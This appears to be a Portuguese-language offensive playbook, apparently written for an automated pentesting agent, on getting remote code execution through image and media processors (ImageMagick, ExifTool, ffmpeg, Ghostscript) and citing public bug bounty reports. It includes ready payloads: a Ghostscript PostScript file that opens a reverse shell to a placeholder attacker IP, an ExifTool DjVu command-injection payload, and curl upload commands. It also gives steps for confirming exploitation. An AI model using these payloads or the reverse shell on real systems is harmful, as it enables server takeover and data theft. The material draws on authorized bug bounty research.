---
title: RCE — Processamento de imagem e mídia
tags: [rce, imagem, video, imagemagick, exiftool, ffmpeg, ghostscript, gifsicle, gm, metadados]
upstream: hexbrainai.com (HackerOne #1858574 HackerOne/ImageMagick, #412021 ImageTragick, #1154542 GitLab/ExifTool, #487008 Flickr/ffmpeg, #1024575 TikTok/ffmpeg, #403417 Semrush/Ghostscript)
---

# RCE — processamento de imagem e mídia

> Todo upload "tratado" (resize, thumb, EXIF, conversão) passa por binários
> poderosos. Esses binários têm **histórico longo de RCE** via metadados,
> formatos exóticos e protocolos embutidos. O upload é só a porta; o RCE está no
> processador.

## Quando usar

- Upload de **imagem/vídeo/PDF** e a resposta traz thumbnail, resize, EXIF
  stripped, conversão, preview.
- A stack usa `ImageMagick`/`GraphicsMagick`, `ExifTool`, `ffmpeg`, `Ghostscript`,
  `libvips`, `gifsicle`.
- Você já provou upload; agora precisa da **execução no processamento**.

## 1. ImageMagick / ImageTragick

`convert`/`gm convert` avaliam protocolos e "pseudo-formats" no `ImageMagick`.

- Semrush #403417 (via Ghostscript): upload de "logo" que vira PostScript; o
  `OutputFile` com `%pipe%` executa comando:
  ```
  %!PS
  userdict /setpagedevice undef
  legal { null restore } stopped { pop } if
  legal
  mark /OutputFile (%pipe%bash -c 'bash -i >& /dev/tcp/SEU-IP/8080 0>&1') currentdevice putdeviceprops
  ```
- ImageTragick (CVE-2016-3714) #412021: `https://`, `ephemeral:`, `msl:` no
  "filename" executam comandos.
- HackerOne #1858574 (CVE-2022-44268): PNG com perfil `tEXt` `profile` fazia o
  ImageMagick **embutir um arquivo local** (`/etc/passwd`) na imagem de saída →
  LFR (arbitrary remote leak). Prova: baixar o PNG processado e ler o profile.

Teste:

```bash
# ImageTragick
curl -F "file=@tragick.png" https://ALVO/upload
# onde tragick.png contém: push graphic-context ... url(https://...) ...
```

## 2. ExifTool (metadados)

GitLab #1154542: o ExifTool **ignora a extensão** e escolhe o parser pelo
conteúdo. Um arquivo DjVu renomeado `.jpg` ativa o parser DjVu, cujos tokens são
**`eval`ados** em Perl. Bypass do escape com barra + newline:

```
(metadata
	(Copyright "\
" . qx{echo vakzz >/tmp/vakzz} . \
" b ") )
```

O `qx{}` executa comando. Prova: upload do arquivo e verificar `/tmp/vakzz` (ou
OOB). Padrão: **qualquer** upload que passe por ExifTool é candidato.

## 3. ffmpeg (HLS/SSRF/LFR)

- Flickr #487008: playlist HLS com referência a **arquivos externos** → local
  file disclosure (e SSRF) no conversor.
- TikTok Ads #1024575: upload de vídeo com **ffmpeg mal configurado** → root no
  sistema; `id`/`ls` foram a prova.

ffmpeg aceita protocolos (`file:`, `http:`, `concat:`, `subfile:`) dentro do
container. Um `.m3u8`/`.avi` pode fazer o servidor ler arquivos ou fazer
requisições (ver `rce-sqli-traversal-e-ssrf-to-rce` para o lado SSRF).

## 4. Ghostscript (PDF/PS)

PDF/PS processado por Ghostscript com `-dSAFER` desligado → `%pipe%`/`OutputFile`
executa. Semrush #403417 é o caso canônico. Procure uploads de `.pdf`, `.eps`,
`.ps` que geram preview.

## 5. Onde o processamento acontece

Descubra o pipeline:

- thumbnail gerado na hora do upload (resize) → `convert`;
- "remover metadados" → `exiftool`;
- preview de vídeo → `ffmpeg`;
- conversão de PDF → `gs`.

O payload certo depende do **binário**, não do endpoint. Confirme a ferramenta
por erro/versão antes de montar o arquivo.

## 6. Confirmação

| Técnica | Prova |
|---|---|
| Comando via `%pipe%`/`qx{}` | saída de `id` ou callback OOB |
| LFR (CVE-2022-44268) | `/etc/passwd` embutido no PNG processado |
| SSRF/LFR ffmpeg | requisição ao listener ou conteúdo de arquivo local |
| RCE ffmpeg | `id` na saída (TikTok #1024575) |

## Evidência mínima (`record_finding`)

- `endpoint` de upload + tipo do arquivo + o binário inferido.
- `evidence`: arquivo processado (PNG com profile vazado) ou saída de `id`/
  callback; para LFR, o trecho do arquivo local embutido (redigido).
- `control_evidence`: upload de imagem benigna processada normalmente.
- `tool`: ImageMagick/ExifTool/ffmpeg/Ghostscript + versão.

## Cobertura (`record_coverage`)

- `binario` — qual processador?
- `vetor` — metadados / protocolo / formato exótico?
- `efeito` — RCE / LFR / SSRF?
- `versao` — versão vulnerável confirmada?
- `contexto` — usuário/host.

## Falsos positivos e kill signals

- Upload processado mas sem execução/leitura (versão corrigida).
- LFR que só lê arquivo **público** (`/etc/hostname`) → impacto baixo.
- `-dSAFER` ativo no Ghostscript → `%pipe%` bloqueado.
- ffmpeg com protocolos desabilitados (`-protocol_whitelist`) → sem SSRF/LFR.
- Arquivo rejeitado por validação de tipo antes do processador.

## Orçamento e parada

- Identifique o binário (erro/versão) antes de montar o payload; cada ferramenta
  tem formato próprio.
- LFR (ImageMagick) é prova mais barata que RCE; comece por ela.
- Se a versão é corrigida, registre e tente outro processador do pipeline.
